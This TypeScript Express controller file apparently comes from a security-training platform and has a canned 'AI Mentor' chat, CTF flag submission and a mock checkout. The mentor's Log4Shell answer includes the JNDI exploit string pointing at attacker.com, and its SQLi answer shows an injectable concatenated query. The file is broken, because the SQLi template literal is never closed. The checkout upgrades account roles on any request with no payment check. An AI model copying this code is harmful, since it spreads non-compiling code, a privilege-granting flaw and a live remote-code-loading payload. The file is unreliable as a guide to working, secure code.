import { Request, Response } from 'express';
import { AuthenticatedRequest } from '../middlewares/auth.middleware';
import prisma from '../lib/db';

export const runAiChat = async (req: Request, res: Response) => {
  try {
    const { message } = req.body;
    if (!message) return res.status(400).json({ error: 'Message content is required' });

    const lowerMessage = message.toLowerCase();
    let reply = `SecureAxis AI Mentor: I have analyzed your request. Please specify your target CVE parameters or payload structure for optimization diagnostics.`;

    if (lowerMessage.includes('log4j') || lowerMessage.includes('log4shell') || lowerMessage.includes('cve-2021-44228')) {
      reply = `### Log4Shell Vulnerability (CVE-2021-44228) Analysis

**Overview**: Log4Shell is a critical remote code execution (RCE) vulnerability in Apache Log4j utility, caused by improper JNDI URL validation inside logging buffers.

**Exploit String**: 
\`\${jndi:ldap://attacker.com/a}\`

**Mitigation**:
- Upgrade to Log4j v2.17.1 or higher.
- Set environment variable: \`FORMAT_MSG_NO_LOOKUPS=true\`.
- Remove the \`JndiLookup\` class from the classpath.`;
    } else if (lowerMessage.includes('sql') || lowerMessage.includes('sqli')) {
      reply = `### SQL Injection (SQLi) Guidance

**Overview**: SQLi occurs when untrusted user inputs are concatenated directly into SQL statement buffers.

**Vulnerable Code**:
\`\`\`sql
SELECT * FROM users WHERE username = '` + ` + username + `' AND password = ...
\`\`\`

**Mitigation**:
- Bind variables using Parameterized prepared statements.
- Example using Node Pg Client:
\`\`\`javascript
db.query('SELECT * FROM users WHERE username = $1', [username])
\`\`\`";
    }

    return res.status(200).json({ reply });
  } catch (error: any) {
    return res.status(500).json({ error: error.message });
  }
};

export const getCtfChallenges = async (req: AuthenticatedRequest, res: Response) => {
  try {
    const challenges = await prisma.ctfChallenge.findMany();
    return res.status(200).json(challenges);
  } catch (error: any) {
    return res.status(500).json({ error: error.message });
  }
};

export const submitCtfFlag = async (req: AuthenticatedRequest, res: Response) => {
  try {
    const { challengeId, flag } = req.body;
    const userId = req.user!.id;

    const challenge = await prisma.ctfChallenge.findUnique({ where: { id: challengeId } });
    if (!challenge) return res.status(404).json({ error: 'Target challenge not found' });

    const isCorrect = flag.trim() === challenge.flag;

    const submission = await prisma.ctfSubmission.create({
      data: {
        userId,
        challengeId,
        isCorrect
      }
    });

    if (!isCorrect) {
      return res.status(200).json({ success: false, message: 'Incorrect flag submission. Retrying.' });
    }

    // Award CTF points and check level up
    await prisma.$transaction(async (tx) => {
      const alreadySolved = await tx.ctfSubmission.findFirst({
        where: { userId, challengeId, isCorrect: true, id: { not: submission.id } }
      });
      if (alreadySolved) return;

      const profile = await tx.userProfile.update({
        where: { userId },
        data: {
          xp: { increment: challenge.points },
          coins: { increment: Math.round(challenge.points / 2) }
        }
      });

      const currentLevel = Math.floor(profile.xp / 500) + 1;
      if (currentLevel !== profile.level) {
        await tx.userProfile.update({
          where: { userId },
          data: { level: currentLevel }
        });
      }
    });

    return res.status(200).json({
      success: true,
      message: `System flag correct! Solved challenge. +${challenge.points} points awarded.`
    });
  } catch (error: any) {
    return res.status(500).json({ error: error.message });
  }
};

export const runMockCheckout = async (req: AuthenticatedRequest, res: Response) => {
  try {
    const { planType, amount } = req.body;
    const userId = req.user!.id;

    const transaction = await prisma.payment.create({
      data: {
        userId,
        amount: parseFloat(amount),
        planType,
        status: 'SUCCESSFUL'
      }
    });

    // Update user role to Organization / premium operator depending on planType
    await prisma.user.update({
      where: { id: userId },
      data: { role: planType === 'ENTERPRISE' ? 'ORGANIZATION' : 'STUDENT' }
    });

    return res.status(200).json({
      message: 'Payment verification completed. Accounts privileges upgraded.',
      transaction
    });
  } catch (error: any) {
    return res.status(500).json({ error: error.message });
  }
};
